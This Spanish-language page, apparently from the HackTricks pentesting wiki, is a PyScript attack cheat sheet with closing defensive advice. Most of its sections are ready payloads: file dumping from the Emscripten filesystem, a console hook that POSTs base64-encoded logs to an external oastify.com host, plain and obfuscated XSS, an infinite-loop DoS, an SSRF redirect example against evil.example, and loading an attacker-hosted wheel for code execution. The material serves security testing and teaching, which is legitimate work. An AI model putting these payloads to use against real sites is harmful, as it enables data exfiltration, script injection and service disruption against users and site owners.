# PyScript

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="pyscript-pentesting-guide"></span>Guía de pentesting de PyScript

PyScript es un nuevo framework desarrollado para integrar Python en HTML, de modo que pueda utilizarse junto con HTML. En esta hoja de referencia encontrarás cómo usar PyScript para tus pruebas de penetración.

### <span class="translation-source-anchor" id="volcando--recuperando-archivos-del-sistema-de-archivos-de-memoria-virtual-de-emscripten"></span><span class="translation-source-anchor" id="dumping--retrieving-files-from-the-emscripten-virtual-memory-filesystem"></span>Volcado y recuperación de archivos del sistema de archivos de memoria virtual de Emscripten:

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Código:

```html
<py-script>
  with open('/lib/python3.10/site-packages/_pyodide/_base.py', 'r') as fin: out
  = fin.read() print(out)
</py-script>
```

Result:

![Guía de pentesting de PyScript - Volcado y recuperación de archivos del sistema de archivos de memoria virtual de Emscripten: = fin.read() print(out)](https://user-images.githubusercontent.com/66295316/166847974-978c4e23-05fa-402f-884a-38d91329bac3.png)

### <span class="translation-source-anchor" id="oob-data-exfiltration-del-sistema-de-archivos-de-memoria-virtual-de-emscripten-monitorización-de-la-consola"></span><span class="translation-source-anchor" id="oob-data-exfiltration-of-the-emscripten-virtual-memory-filesystem-console-monitoring"></span>[Exfiltración OOB de datos del sistema de archivos de memoria virtual de Emscripten (supervisión de la consola)](https://github.com/s/jcd3T19P0M8QRnU1KRDk/~/changes/Wn2j4r8jnHsV8mBiqPk5/blogs/the-art-of-vulnerability-chaining-pyscript)

`CVE ID: CVE-2022-30286`.<sup>[[3]](#references)[[7]](#references)</sup>\
\
Código:

```html
<py-script>
  x = "CyberGuy" if x == "CyberGuy": with
  open('/lib/python3.10/asyncio/tasks.py') as output: contents = output.read()
  print(contents) print('
  <script>
    console.pylog = console.log
    console.logs = []
    console.log = function () {
      console.logs.push(Array.from(arguments))
      console.pylog.apply(console, arguments)
      fetch("http://9hrr8wowgvdxvlel2gtmqbspigo8cx.oastify.com/", {
        method: "POST",
        headers: { "Content-Type": "text/plain;charset=utf-8" },
        body: JSON.stringify({ content: btoa(console.logs) }),
      })
    }
  </script>
  ')
</py-script>
```

Result:

![Volcado y recuperación de archivos del sistema de archivos de memoria virtual de Emscripten - Exfiltración OOB de datos del sistema de archivos de memoria virtual de Emscripten (supervisión de la consola): Cross Site Scripting...](https://user-images.githubusercontent.com/66295316/166848198-49f71ccb-73cf-476b-b8f3-139e6371c432.png)

### <span class="translation-source-anchor" id="cross-site-scripting-ordinary"></span>Cross Site Scripting (convencional)

Code:

```python
<py-script>
        print("<img src=x onerror='alert(document.domain)'>")
</py-script>
```

Result:

![Exfiltración OOB de datos del sistema de archivos de memoria virtual de Emscripten (supervisión de la consola) - Cross Site Scripting (convencional): Cross Site Scripting (ofuscado en Python)](https://user-images.githubusercontent.com/66295316/166848393-e835cf6b-992e-4429-ad66-bc54b98de5cf.png)

### <span class="translation-source-anchor" id="cross-site-scripting-python-obfuscated"></span>Cross Site Scripting (ofuscado en Python)

Code:

```python
<py-script>
sur = "\u0027al";fur = "e";rt = "rt"
p = "\x22x$$\x22\x29\u0027\x3E"
s = "\x28";pic = "\x3Cim";pa = "g";so = "sr"
e = "c\u003d";q = "x"
y = "o";m = "ner";z = "ror\u003d"

print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)
</py-script>
```

Result:

![Cross Site Scripting (convencional) - Cross Site Scripting (ofuscado en Python): print(pic+pa+" "+so+e+q+" "+y+m+z+sur+fur+rt+s+p)](https://user-images.githubusercontent.com/66295316/166848370-d981c94a-ee05-42a8-afb8-ccc4fc9f97a0.png)

### <span class="translation-source-anchor" id="cross-site-scripting-javascript-obfuscation"></span>Cross Site Scripting (ofuscación de JavaScript)

Code:

```html
<py-script>
  prinht(""
  <script>
    var _0x3675bf = _0x5cf5
    function _0x5cf5(_0xced4e9, _0x1ae724) {
      var _0x599cad = _0x599c()
      return (
        (_0x5cf5 = function (_0x5cf5d2, _0x6f919d) {
          _0x5cf5d2 = _0x5cf5d2 - 0x94
          var _0x14caa7 = _0x599cad[_0x5cf5d2]
          return _0x14caa7
        }),
        _0x5cf5(_0xced4e9, _0x1ae724)
      )
    }
    ;(function (_0x5ad362, _0x98a567) {
      var _0x459bc5 = _0x5cf5,
        _0x454121 = _0x5ad362()
      while (!![]) {
        try {
          var _0x168170 =
            (-parseInt(_0x459bc5(0x9e)) / 0x1) *
              (parseInt(_0x459bc5(0x95)) / 0x2) +
            (parseInt(_0x459bc5(0x97)) / 0x3) *
              (-parseInt(_0x459bc5(0x9c)) / 0x4) +
            -parseInt(_0x459bc5(0x99)) / 0x5 +
            (-parseInt(_0x459bc5(0x9f)) / 0x6) *
              (parseInt(_0x459bc5(0x9d)) / 0x7) +
            (-parseInt(_0x459bc5(0x9b)) / 0x8) *
              (-parseInt(_0x459bc5(0x9a)) / 0x9) +
            -parseInt(_0x459bc5(0x94)) / 0xa +
            (parseInt(_0x459bc5(0x98)) / 0xb) *
              (parseInt(_0x459bc5(0x96)) / 0xc)
          if (_0x168170 === _0x98a567) break
          else _0x454121["push"](_0x454121["shift"]())
        } catch (_0x5baa73) {
          _0x454121["push"](_0x454121["shift"]())
        }
      }
    })(_0x599c, 0x28895),
      prompt(document[_0x3675bf(0xa0)])
    function _0x599c() {
      var _0x34a15f = [
        "15170376Sgmhnu",
        "589203pPKatg",
        "11BaafMZ",
        "445905MAsUXq",
        "432bhVZQo",
        "14792bfmdlY",
        "4FKyEje",
        "92890jvCozd",
        "36031bizdfX",
        "114QrRNWp",
        "domain",
        "3249220MUVofX",
        "18cpppdr",
      ]
      _0x599c = function () {
        return _0x34a15f
      }
      return _0x599c()
    }
  </script>
  "")
</py-script>
```

Result:

![Cross Site Scripting (ofuscado en Python) - Cross Site Scripting (ofuscación de JavaScript): Ataque DoS (bucle infinito)](https://user-images.githubusercontent.com/66295316/166848442-2aece7aa-47b5-4ee7-8d1d-0bf981ba57b8.png)

### <span class="translation-source-anchor" id="dos-attack-bucle-infinito"></span><span class="translation-source-anchor" id="dos-attack-infinity-loop"></span>Ataque DoS (bucle infinito)

Code:

```html
<py-script>
  while True:
  print("&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;&nbsp;")
</py-script>
```

Result:

![Cross Site Scripting (ofuscación de JavaScript) - Ataque DoS (bucle infinito):...](https://user-images.githubusercontent.com/66295316/166848534-3e76b233-a95d-4cab-bb2c-42dbd764fefa.png)

---

## <span class="translation-source-anchor" id="new-vulnerabilities--techniques-2023-2025"></span>Nuevas vulnerabilidades y técnicas (2023-2025)

### <span class="translation-source-anchor" id="server-side-request-forgery-mediante-redirects-no-controlados-cve-2025-50182"></span><span class="translation-source-anchor" id="server-side-request-forgery-via-uncontrolled-redirects-cve-2025-50182"></span>Falsificación de solicitudes del lado del servidor mediante redirecciones no controladas (CVE-2025-50182)

`urllib3 >= 2.2.0, < 2.5.0` ignora los parámetros de solicitud `redirect` y `retries` cuando se usa con el transporte de navegador de Pyodide. Si un atacante puede influir en las URL de destino, el código podría seguir redirecciones entre dominios incluso cuando se le solicite a urllib3 que las desactive, lo que socavaría las defensas contra SSRF.<sup>[[1]](#references)[[4]](#references)</sup>

```html
<script type="py">
import urllib3
http = urllib3.PoolManager()
r = http.request(
    "GET",
    "https://evil.example/302",
    retries=False,
    redirect=False,
)  # ignored by affected Pyodide/browser runtimes
print(r.status, r.url)
</script>
```

Actualiza a `urllib3 >= 2.5.0` para Node.js, pero no confíes en urllib3 para desactivar las redirecciones en los navegadores; valida los destinos o usa una lista de permitidos antes de realizar solicitudes.<sup>[[4]](#references)</sup>

### <span class="translation-source-anchor" id="arbitrary-package-loading--supply-chain-attacks"></span>Carga arbitraria de paquetes y ataques a la cadena de suministro

La configuración de Pyodide de PyScript acepta URL arbitrarias de paquetes wheel en `packages`; si un atacante puede modificar o inyectar esa configuración, una importación posterior podría ejecutar Python controlado por el atacante en el navegador de la víctima.<sup>[[5]](#references)[[6]](#references)</sup>

```html
<py-config>
packages = ["https://attacker.tld/payload-0.0.1-py3-none-any.whl"]
</py-config>
<script type="py">
import payload  # executes attacker-controlled code at import
</script>
```

Pyodide puede instalar wheels de Python puro desde URL arbitrarias sin necesidad de compilar el paquete para WebAssembly.<sup>[[6]](#references)</sup> Mantén esta configuración bajo control de los desarrolladores, permite únicamente nombres de paquetes o URL exactos y verifica los hashes de los wheels remotos durante la compilación o el despliegue.

### <span class="translation-source-anchor" id="cambios-en-la-sanitización-de-la-salida-2023"></span><span class="translation-source-anchor" id="output-sanitisation-changes-2023"></span>Cambios en la sanitización de la salida (2023 en adelante)

* En la implementación 2022.05.1 utilizada en los ejemplos heredados, `print()` escribe la salida `text/plain` sin escapar el HTML, por lo que es vulnerable a XSS.<sup>[[8]](#references)</sup>
* El helper actual `display()` **escapa el HTML de forma predeterminada** para las cadenas de texto sin formato; el marcado sin procesar debe envolverse en `pyscript.HTML()`.<sup>[[2]](#references)</sup>

```python
from pyscript import display, HTML

display("<b>escaped</b>")          # renders literally

display(HTML("<b>not-escaped</b>")) # executes as HTML -> potential XSS if untrusted
```

Usa `display()` con entradas no confiables y no pases cadenas no confiables a `HTML()`.<sup>[[2]](#references)</sup>

---

## <span class="translation-source-anchor" id="mejores-prácticas-defensivas"></span><span class="translation-source-anchor" id="defensive-best-practices"></span>Mejores prácticas de defensa

* **Mantén los paquetes actualizados** : usa `urllib3 >= 2.5.0` en Node.js y revisa por separado las suposiciones sobre las redirecciones del navegador.<sup>[[4]](#references)</sup>
* **Restringe las fuentes de paquetes** : permite únicamente nombres de PyPI o URL exactas y confiables, y verifica los hashes de los wheels remotos durante la compilación o el despliegue.<sup>[[5]](#references)[[6]](#references)</sup>
* **Refuerza la política de seguridad del contenido** : prohíbe JavaScript en línea (`script-src 'self' 'sha256-…'`) para impedir que se ejecuten los bloques `<script>` inyectados.
* **Prohíbe las etiquetas `<py-script>` / `<script type="py">` proporcionadas por el usuario** : sanitiza el HTML en el servidor antes de devolverlo a otros usuarios.
* **Aísla los workers** : si no necesitas acceso síncrono al DOM desde los workers, habilita la opción `sync_main_only` para evitar `SharedArrayBuffer` y los requisitos asociados de encabezados CORS.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [NVD – CVE-2025-50182](https://nvd.nist.gov/vuln/detail/CVE-2025-50182)
- [2] [Documentación de los elementos integrados de PyScript – `display` y `HTML`](https://docs.pyscript.net/2024.6.1/user-guide/builtins/)
- [3] [Cyber Guy - El arte de encadenar vulnerabilidades (PyScript)](https://cyber-guy.gitbook.io/cyber-guy/blogs/the-art-of-vulnerability-chaining-pyscript)
- [4] [Aviso de seguridad de urllib3 – CVE-2025-50182](https://github.com/urllib3/urllib3/security/advisories/GHSA-48p4-8xcf-vxj5)
- [5] [Documentación de configuración de PyScript: paquetes y `sync_main_only`](https://docs.pyscript.net/2026.7.3/user-guide/configuration/)
- [6] [Pyodide – Carga de paquetes](https://pyodide.org/en/stable/usage/loading-packages.html)
- [7] [NVD – CVE-2022-30286](https://nvd.nist.gov/vuln/detail/CVE-2022-30286)
- [8] [Implementación de `pyscript.py` en PyScript 2022.05.1](https://github.com/pyscript/pyscript/blob/2022.05.1/pyscriptjs/src/pyscript.py)

{{#include ../../banners/hacktricks-training.md}}
